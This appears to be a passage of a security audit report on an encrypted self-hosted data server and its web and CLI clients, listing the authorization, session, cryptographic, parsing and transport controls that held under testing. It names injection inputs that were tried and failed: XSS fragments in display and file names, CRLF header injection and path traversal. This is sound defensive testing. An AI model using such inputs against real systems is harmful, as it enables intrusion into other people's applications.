- Circle and Trustee matrix (AUTHZ, BLACKBOX): rename, rotate, delete, features, add/alter/remove Trustee, set secrets refused for non-administrators and other Circles' administrators; READ and WRITE cannot promote themselves or others; a Trustee may leave but not remove others; the last Trustee cannot leave; the System Administrator cannot add himself and has no data access without being a Trustee; `createCircle` ignores `memberId` for non-administrators.
- Roles (AUTHZ, BLACKBOX): a second administrator can create and delete STANDARD accounts, rename Circles, set settings and status keys, but cannot create, alter or delete administrators, delete the first administrator, call the MasterKey operation or read Circle data without being a Trustee (what it can do beyond that is ACCESS-1); `createMember`, `alterMember`, `deleteMember`, settings, status, features, MasterKey are refused for STANDARD; mass assignment of `memberRole`, `memberId`, `circleId`, `trustLevel`, `action`, `added`, authorship fields is ignored; role changes are read live on each request; the display name of another Member cannot be changed.
- Invitations (AUTHZ, CRYPTO, BLACKBOX): non-admin without Circle, non-admin in the Circle, admin of another Circle and `memberRole: ADMIN` are refused; an invitation never gives the ADMIN role; the token (256 bits) is single use when sequential; an unknown name, an account without invitation and a wrong token give the same refusal (two HMACs, constant-time compare); a pending name cannot be invited twice.
- Authentication and sessions (AUTHZ, CRYPTO, BLACKBOX, HTTP): missing, empty, malformed and wrong-type credentials, a session of another user, `credentialType` confusion, a download token or status key used as Session and vice versa are refused; `accountName` in a Session request is ignored; session token 256 bits, only an HMAC stored, keys derived with HKDF and bound to member and expiry; absolute expiry enforced (62 s test with a 1-minute setting); logout ends only its own Session; a new passphrase, invalidate and deletion end all Sessions and download tokens; Sessions cannot log in, change the passphrase, rename or invalidate the account; truncated, extended and zero tokens refused; more than the per-member maximum ends the oldest; query-string session tokens are not accepted; `mustChangePassphrase` accounts get 428 everywhere except login, logout, own fetch and the passphrase change (REST, legacy API, download token, socket); own account delete/invalidate need the passphrase.
- Timing and answers (CRYPTO, HTTP, BLACKBOX): with default settings 40 interleaved wrong logins each for an existing account, an unknown name, a pending-invitation name and the administrator had the same median (about 0.21 s) and the same message (0.24 s vs 0.26 s in BLACKBOX); the oracle exists only through a circleId (AUTH-3) or after an iteration change (AUTH-8).
- Lock mechanics when on (CRYPTO): the counter is incremented atomically in a transaction of its own before the check, so parallel requests cannot make more guesses than the limit; case variants, whitespace and 30 parallel requests hit one counter; a locked account is answered like a wrong passphrase after the same work; a right passphrase clears and a new passphrase ends the lock.
- Passphrase handling (CRYPTO, BLACKBOX): the entropy floor catches repeats, sequences, leet words and name-based passphrases and refuses weak ones at claim, create, change and acceptance (but see CRYPTO-1); a changed passphrase gets new keys and wraps all Circle Secrets anew under the Circle locks; an administrator-made account must change its passphrase first; the numeric lock, window and place settings are range-checked.
- Trustee removal and rotation (CRYPTO, DATA, AUTHZ): after removal the member's Session, passphrase request, download token and socket access are refused at once (`LEFT ... access ended`); the Circle Secret rotates (explicit and lazy) and data stays readable for the remaining Trustees throughout (6 reads during a rotation); after 70+ concurrent rotations with writes every object has the active key and decrypts.
- Download tokens (AUTHZ, HTTP, BLACKBOX, RUNE, CRYPTO): valid only for the object they were made for (AAD), refused after tampering, after removal from the Circle, after logout, after content replacement and after a passphrase change; not usable as Bearer, on other endpoints or for upload; Authorization header wins over `?token`; range and HEAD work; no token in the stone log; the Rune client keeps them in memory only.
- Cryptographic bindings (CRYPTO, DATA): Trustee wraps are bound to Circle, Member and key id on both layers; member private keys to external id and algorithm (and expiry for session copies); Data Objects to circle id, object id and secret version with per-write random salt; invitation grants to invited member and Circle; download tokens to the object id; the MasterKey outer layer adds version and algorithm; STREAM chunking (last-chunk flag, index in the nonce, header in AAD) defeats truncation, extension, reordering and swapping; HybridKem binds the transcript; randomness is SecureRandom everywhere (PBKDF2 salt 128 bits, redrawn on passphrase change); no key/nonce pair repeats on rotation. A database writer who drops or swaps parts makes the download fail (truncated stream or 500), never silently wrong content.
- Peers channel as seen by a database user (DATA, CRYPTO): messages are sealed with the MasterKey with the sender in the AAD; forging, altering the sender, replay after the 120 s window, replay of a heard number, messages from before the stone connected and wrong versions are dropped before delivery; a stone without the MasterKey cannot say anything (the only weakness is the assembly step, PEER-1).
- Database and queries (DATA): all 162 uses of createQuery, createNamedQuery, createNativeQuery, prepareStatement and createStatement read: every value bound, the three dynamic ones build only from constants or `?` counts, the LIKE prefix escapes `!`, `%`, `_`; name uniqueness races (16 concurrent addData with case variants, createCircle, createMember): exactly one winner, no duplicates; the stored-bytes counter equals the sum of the parts after churn, aborted uploads and concurrent uploads; deleteCircle cascades completely and the root folder cannot be deleted by API; schema creation by two stones at once works (advisory lock) and the version row refuses a newer or too old schema; the lock order for deleting a Member refreshes after the lock; the first-claim race over two stones gave one System Administrator.
- Requests and parsing (HTTP, BLACKBOX): JSON over 16 MiB gets 413, chunked JSON 411, unauthenticated 60 MB PUT 401 in 0.1 s; depth 200000, huge numbers, malformed JSON, invalid enums, duplicate keys, unknown fields give 400/406 without stack trace; 2178 (HTTP) and 22,324 (BLACKBOX) fuzzed requests over every operation produced no class names, SQL or stack traces in answers (the leaks that exist are INPUT-3); other content types give 415; path traversal variants, TRACE, PATCH, unknown methods give 404/405; header limits (15 KB Authorization 401, 30 KB header 431, 10 KB URL 414) and CRLF injection in query, path, Range, If-Range, Content-Type fail safely.
- Content serving (HTTP, BLACKBOX, RUNE, AUTHZ): only jpeg/png/webp/mp4/webm inline; svg and html as `application/octet-stream` attachment with nosniff, CSP `sandbox`, CORP same-origin, `Cache-Control: private, no-store` and `Referrer-Policy: no-referrer`; Range requests (single, suffix, open ended, inverted, multiple, overflowing, 5000 ranges, control characters) correct; thumbnails accept only images and 256 KiB; invalid media types (CR LF) are rejected; streaming upload needs WRITE in the object's Circle and refuses folders, entries and thumbnails.
- Features and calendar (AUTHZ, BLACKBOX): only the System Administrator declares features; only a Circle administrator switches them; `event` add needs WRITE, `activity` add needs ADMIN; change/remove of an event by author or administrator, of an activity by an administrator only; entries of c1 are not reachable through c2's feature path; the generic data API refuses to touch entries and feature folders; switched-off features are hidden; the same manager serves REST, legacy API and socket.
- WebSocket (AUTHZ, HTTP, BLACKBOX): the first frame must be AUTH (else 1008), AUTH within 10 s, bad or duplicate AUTH refused, frames over 64 KiB closed with 1009, a 20000-frame flood closes the connection without harming the stone, `JOIN` needs READ, a non-member's JOIN/SIGNAL/LIST/ADD/GET/COUNT is refused and an unknown Circle gives the same 403 as a foreign one; access ends at once when the Trustee is removed; Origin is not checked but the token in the first frame prevents cross-site hijack.
- Transport, CORS, management (HTTP, AUTHZ, CRYPTO, OPS): no cookies anywhere (no CSRF surface), CORS headers only for the configured origin, JSON endpoints need `application/json` (preflight cross-origin); TLS 1.2/1.3 only, misconfigured TLS fails closed, `EDS_INSECURE_REQUESTS=disabled` leaves only HTTPS; the management interface is bound to 127.0.0.1 by default and shows only `/q/health` (counts and DB kind; `/q/metrics`, `/q/dev`, `/q/info`, `/q/openapi`, `/q/swagger-ui`, `/q/arc` are 404); no dev or actuator endpoints, no source maps.
- MasterKey (HTTP, CRYPTO): only `file:` (no host) and https, no redirects, size and time bounded, error text without the URL; once unlocked only the System Administrator can use it and the passphrase is checked before any URL is read; a different secret is refused; no secret, token or key appeared in the stone log (grep of every secret used).
- Rune (RUNE): no `eval`, `new Function`, `document.write`, `insertAdjacentHTML`, `outerHTML`, `srcdoc`, `DOMParser`, `window.open` or `on*` attribute from data; the 5 `innerHTML` uses take constants; a headless Chromium run with `<img onerror>`, `<script>`, `<svg onload>`, `<iframe srcdoc>`, `javascript:` and markdown-style links in display name, Circle name, chat, calendar fields, location note and file names showed everything literally (`window.__xss` undefined, no elements created); no Markdown or linkification; CSP on app paths has no `unsafe-inline`/`unsafe-eval`, with X-Frame-Options DENY, Referrer-Policy and nosniff; previews only image/video in `<img>`/`<video>`; service worker caches only the app shell, never `api/` or `q/`; invitation token and chamber secret stay in the URL fragment and are removed with `history.replaceState`; WebSocket authenticates by frame; no `message` listener on window; account key non-extractable; Stones window renders remote status as text and sends the stone key only as an Authorization header with `credentials: 'omit'`; the bundle has two font packages and exact-pinned dev tools with integrity hashes, no CDN.
- Tolk and operations (OPS): standard `crypto/tls` verification (MinVersion 1.2, no `InsecureSkipVerify`), Bearer token in a header or the first WebSocket frame, never in a URL; config.json AES-256-GCM with PBKDF2-HMAC-SHA256 600k, 0600 via temp file and atomic rename, passphrases only from prompt, stdin or file; the agent socket directory must be 0700 and owned by the user, socket 0600, handover over a pipe; `LocalName` removes `/`, `\` and NUL, existing files are not replaced without `--force`, the TUI uses `O_EXCL`; the WebSocket client checks RFC 6455 and caps messages at 1 MiB; JSON answers capped at 16 MiB, `--output json` and `chat --plain` escape control characters; calendar export escapes line breaks in ICS fields; eds.sh and `stone` run the container as UID 1001, mount the MasterKey read-only, pass secrets by name, publish ports on 127.0.0.1, do not publish the health port, validate the instance name, use `umask 077`, read the env file with sed without executing it; logs hold no credentials, sessions or bodies and a CR/LF in an account name did not forge a log line; dependency pinning (vendored Go modules, Maven versions as properties with a Quarkus BOM, justified `.grype.yaml` ignores).
- Races and integrity (BLACKBOX, DATA): parallel Circle-name and member-name creation, rename to the same name, add data while deleting the Circle, reads while deleting a Member and parallel fresh-stone claims gave exactly one winner, no 500 and no orphan (except AUTH-5 and DATA-4).

